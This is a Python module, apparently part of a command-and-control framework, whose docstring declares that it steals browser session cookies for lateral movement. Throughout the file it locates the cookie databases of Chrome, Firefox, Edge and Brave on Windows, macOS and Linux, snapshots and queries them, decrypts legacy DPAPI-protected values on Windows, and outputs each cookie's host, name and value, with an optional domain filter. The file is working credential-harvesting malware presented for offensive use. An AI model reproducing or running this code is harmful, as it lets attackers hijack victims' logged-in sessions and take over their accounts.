"""Browser cookie extraction — steal session cookies for lateral movement.
Supports Chrome, Firefox, Edge, Brave across Linux, macOS, Windows.

Firefox stores cookie values in plaintext. Chromium-family cookie values are
validated by `_browser_formats` and legacy blobs go through the shared
`_platform_data.unprotect()` interface, which decrypts legacy DPAPI blobs on
Windows. Versioned `v10`/`v11` blobs, and values on Linux/macOS where key
derivation is not implemented, are returned base64-encoded.
"""

import base64
import os
import shutil
import sqlite3
import sys
import tempfile
from collections.abc import Iterator
from contextlib import contextmanager
from typing import Any

from c2.modules._browser_formats import validate_encrypted_value
from c2.modules._platform_data import unprotect


@contextmanager
def _snapshot_db(db_path: str) -> Iterator[sqlite3.Connection]:
    """Copy a SQLite DB into a private temp dir; close and remove it on exit."""
    with tempfile.TemporaryDirectory(prefix="c2_cookies_") as workdir:
        copy_path = os.path.join(workdir, os.path.basename(db_path))
        shutil.copy2(db_path, copy_path)
        conn = sqlite3.connect(copy_path)
        try:
            yield conn
        finally:
            conn.close()


def _decode_cookie_value(encrypted_value: object) -> tuple[str, Any]:
    """Return the displayed cookie value plus the shared decryption result.

    `_platform_data.unprotect()` distinguishes malformed/empty input from an
    unavailable backend. Callers keep the existing fallback (base64 of the
    bytes, or an empty string for non-bytes) so output formats do not change,
    while the returned result lets the harvesters report why no decryption
    occurred.
    """
    result = unprotect(encrypted_value)  # type: ignore[arg-type]
    if result.ok and result.value is not None:
        return result.value, result
    if isinstance(encrypted_value, (bytes, bytearray, memoryview)):
        # Keep the existing decoder as the single source of the fallback value
        # so validation/format handling added to it cannot be bypassed here.
        return _decrypt_chrome_cookie(bytes(encrypted_value)), result
    return "", result


def _diagnostic_lines(results: list[Any]) -> list[str]:
    """Format one human-readable diagnostic per distinct non-OK outcome."""
    seen: dict[tuple[str, str], None] = {}
    for result in results:
        status = result.status.value if hasattr(result.status, "value") else str(result.status)
        reason = result.reason or "no reason reported"
        seen[(status, reason)] = None

    lines: list[str] = []
    for status, reason in seen:
        if status == "invalid":
            lines.append(
                f"  [diagnostic: invalid protected value ({reason}); value not decoded]"
            )
        else:
            lines.append(
                f"  [diagnostic: decryption unavailable ({reason}); "
                "values shown as base64 ciphertext, not plaintext]"
            )
    return lines


def run(args: list[str]) -> str:
    """Module entry point.
    
    Usage:
        browser_cookies all      — extract from all browsers
        browser_cookies chrome   — Chrome/Chromium only
        browser_cookies firefox  — Firefox only
        browser_cookies edge     — Edge only
        browser_cookies brave    — Brave only
        browser_cookies domain <domain> — filter by domain (e.g., google.com)
    """
    if not args:
        return "Usage: browser_cookies all|chrome|firefox|edge|brave|domain <domain>"
    
    method = args[0].lower()
    
    if method == "all":
        return harvest_all()
    elif method == "domain":
        if len(args) < 2:
            return "Usage: browser_cookies domain <domain>"
        return harvest_all(domain_filter=args[1])
    elif method in ("chrome", "firefox", "edge", "brave"):
        dispatch = {
            "chrome": harvest_chrome,
            "firefox": harvest_firefox,
            "edge": harvest_edge,
            "brave": harvest_brave,
        }
        try:
            return dispatch[method]()
        except Exception as e:
            return f"{method.title()} cookie harvest failed: {e}"
    else:
        return f"Unknown method: {method}"


def _has_cookies(output: str) -> bool:
    """Whether a harvest result contains cookies rather than an empty response."""
    return bool(output) and not output.startswith(("No ", "Unsupported platform"))


def harvest_all(domain_filter: str | None = None) -> str:
    """Extract cookies from all supported browsers."""
    results = []

    for name, func in [
        ("Chrome", harvest_chrome),
        ("Firefox", harvest_firefox),
        ("Edge", harvest_edge),
        ("Brave", harvest_brave),
    ]:
        try:
            output = func(domain_filter=domain_filter)
            if _has_cookies(output):
                results.append(f"=== {name} ===\n{output}")
        except Exception as e:
            results.append(f"=== {name} === ERROR: {e}")

    if not results:
        return "No cookies found in any browser"

    return "\n\n".join(results)


def _decrypt_chrome_cookie(encrypted_value: object) -> str:
    """Decode a Chromium cookie value, falling back to base64 of the blob.

    Values are first validated and classified by `_browser_formats`. Recognised
    `v10`/`v11` blobs are not passed to the legacy DPAPI path; they and invalid
    values fall back to base64 of the available bytes. Legacy values use the
    shared platform interface, returning plaintext on DPAPI success and base64
    otherwise so the existing output format is preserved.
    """
    validation = validate_encrypted_value(encrypted_value)
    if validation.value is None:
        return ""
    if not validation.is_legacy:
        return base64.b64encode(validation.value).decode()

    result = unprotect(validation.value)
    if result.ok and result.value is not None:
        return result.value
    return base64.b64encode(validation.value).decode()


def harvest_chrome(domain_filter: str | None = None) -> str:
    """Extract Chrome/Chromium cookies."""
    if sys.platform == "linux":
        candidates = [
            os.path.expanduser("~/.config/google-chrome/Default/Cookies"),
            os.path.expanduser("~/.config/chromium/Default/Cookies"),
            os.path.expanduser("~/.config/BraveSoftware/Brave-Browser/Default/Cookies"),
        ]
    elif sys.platform == "darwin":
        candidates = [
            os.path.expanduser("~/Library/Application Support/Google/Chrome/Default/Cookies"),
        ]
    elif sys.platform == "win32":
        local = os.environ.get("LOCALAPPDATA", "")
        candidates = [
            os.path.join(local, "Google/Chrome/User Data/Default/Cookies"),
        ]
    else:
        return "Unsupported platform"
    
    for db_path in candidates:
        if not os.path.isfile(db_path):
            continue
        
        try:
            query = "SELECT host_key, name, encrypted_value, expires_utc, is_secure FROM cookies"
            params = []

            if domain_filter:
                query += " WHERE host_key LIKE ?"
                params.append(f"%{domain_filter}%")

            with _snapshot_db(db_path) as conn:
                rows = conn.execute(query, params).fetchall()

            if not rows:
                continue
            
            lines = [f"Chrome DB: {db_path} ({len(rows)} cookies)"]
            cookie_lines: list[str] = []
            diagnostics: list[Any] = []

            for host, name, encrypted_value, expires, is_secure in rows:
                value, result = _decode_cookie_value(encrypted_value)
                if not result.ok:
                    diagnostics.append(result)

                secure_flag = " [HTTPS]" if is_secure else ""
                cookie_lines.append(f"  {host}{secure_flag} | {name} = {value[:50]}{'...' if len(value) > 50 else ''}")

            lines.extend(_diagnostic_lines(diagnostics))
            lines.extend(cookie_lines)
            return "\n".join(lines)
        
        except Exception as e:
            return f"Chrome cookie harvest failed ({db_path}): {e}"
    
    return "No Chrome/Chromium Cookies database found"


def harvest_firefox(domain_filter: str | None = None) -> str:
    """Extract Firefox cookies."""
    if sys.platform == "linux":
        profile_dir = os.path.expanduser("~/.mozilla/firefox")
    elif sys.platform == "darwin":
        profile_dir = os.path.expanduser("~/Library/Application Support/Firefox/Profiles")
    elif sys.platform == "win32":
        appdata = os.environ.get("APPDATA", "")
        profile_dir = os.path.join(appdata, "Mozilla/Firefox/Profiles")
    else:
        return "Unsupported platform"
    
    if not os.path.isdir(profile_dir):
        return "No Firefox profile directory found"
    
    found_cookies: list[tuple[str, list[tuple[Any, ...]] | str]] = []

    for profile in os.listdir(profile_dir):
        cookies_path = os.path.join(profile_dir, profile, "cookies.sqlite")

        if not os.path.isfile(cookies_path):
            continue

        try:
            query = "SELECT host, name, value, expiry, isSecure FROM moz_cookies"
            params = []

            if domain_filter:
                query += " WHERE host LIKE ?"
                params.append(f"%{domain_filter}%")

            with _snapshot_db(cookies_path) as conn:
                rows = conn.execute(query, params).fetchall()

            if rows:
                found_cookies.append((profile, rows))

        except Exception as e:
            found_cookies.append((profile, f"ERROR: {e}"))
    
    if not found_cookies:
        return "No Firefox cookies found"
    
    lines = []
    for profile, data in found_cookies:
        if isinstance(data, str):
            lines.append(f"Firefox Profile: {profile}\n  {data}")
        else:
            lines.append(f"Firefox Profile: {profile} ({len(data)} cookies)")
            for host, name, value, expiry, is_secure in data:
                secure_flag = " [HTTPS]" if is_secure else ""
                lines.append(f"  {host}{secure_flag} | {name} = {value[:50]}{'...' if len(value) > 50 else ''}")
    
    return "\n".join(lines)


def harvest_edge(domain_filter: str | None = None) -> str:
    """Extract Edge cookies (Chromium-based, same format as Chrome)."""
    if sys.platform == "win32":
        local = os.environ.get("LOCALAPPDATA", "")
        db_path = os.path.join(local, "Microsoft/Edge/User Data/Default/Cookies")
    elif sys.platform == "linux":
        db_path = os.path.expanduser("~/.config/microsoft-edge/Default/Cookies")
    elif sys.platform == "darwin":
        db_path = os.path.expanduser("~/Library/Application Support/Microsoft Edge/Default/Cookies")
    else:
        return "Unsupported platform"
    
    if not os.path.isfile(db_path):
        return "No Edge Cookies database found"
    
    try:
        query = "SELECT host_key, name, encrypted_value, expires_utc, is_secure FROM cookies"
        params = []

        if domain_filter:
            query += " WHERE host_key LIKE ?"
            params.append(f"%{domain_filter}%")

        with _snapshot_db(db_path) as conn:
            rows = conn.execute(query, params).fetchall()

        if not rows:
            return "No Edge cookies found"
        
        lines = [f"Edge DB: {db_path} ({len(rows)} cookies)"]
        cookie_lines: list[str] = []
        diagnostics: list[Any] = []

        for host, name, encrypted_value, expires, is_secure in rows:
            value, result = _decode_cookie_value(encrypted_value)
            if not result.ok:
                diagnostics.append(result)

            secure_flag = " [HTTPS]" if is_secure else ""
            cookie_lines.append(f"  {host}{secure_flag} | {name} = {value[:50]}{'...' if len(value) > 50 else ''}")

        lines.extend(_diagnostic_lines(diagnostics))
        lines.extend(cookie_lines)
        return "\n".join(lines)
    
    except Exception as e:
        return f"Edge cookie harvest failed: {e}"


def harvest_brave(domain_filter: str | None = None) -> str:
    """Extract Brave cookies (Chromium-based, same format as Chrome)."""
    if sys.platform == "linux":
        db_path = os.path.expanduser("~/.config/BraveSoftware/Brave-Browser/Default/Cookies")
    elif sys.platform == "darwin":
        db_path = os.path.expanduser("~/Library/Application Support/BraveSoftware/Brave-Browser/Default/Cookies")
    elif sys.platform == "win32":
        local = os.environ.get("LOCALAPPDATA", "")
        db_path = os.path.join(local, "BraveSoftware/Brave-Browser/User Data/Default/Cookies")
    else:
        return "Unsupported platform"
    
    if not os.path.isfile(db_path):
        return "No Brave Cookies database found"
    
    try:
        query = "SELECT host_key, name, encrypted_value, expires_utc, is_secure FROM cookies"
        params = []

        if domain_filter:
            query += " WHERE host_key LIKE ?"
            params.append(f"%{domain_filter}%")

        with _snapshot_db(db_path) as conn:
            rows = conn.execute(query, params).fetchall()

        if not rows:
            return "No Brave cookies found"
        
        lines = [f"Brave DB: {db_path} ({len(rows)} cookies)"]
        cookie_lines: list[str] = []
        diagnostics: list[Any] = []

        for host, name, encrypted_value, expires, is_secure in rows:
            value, result = _decode_cookie_value(encrypted_value)
            if not result.ok:
                diagnostics.append(result)

            secure_flag = " [HTTPS]" if is_secure else ""
            cookie_lines.append(f"  {host}{secure_flag} | {name} = {value[:50]}{'...' if len(value) > 50 else ''}")

        lines.extend(_diagnostic_lines(diagnostics))
        lines.extend(cookie_lines)
        return "\n".join(lines)
    
    except Exception as e:
        return f"Brave cookie harvest failed: {e}"
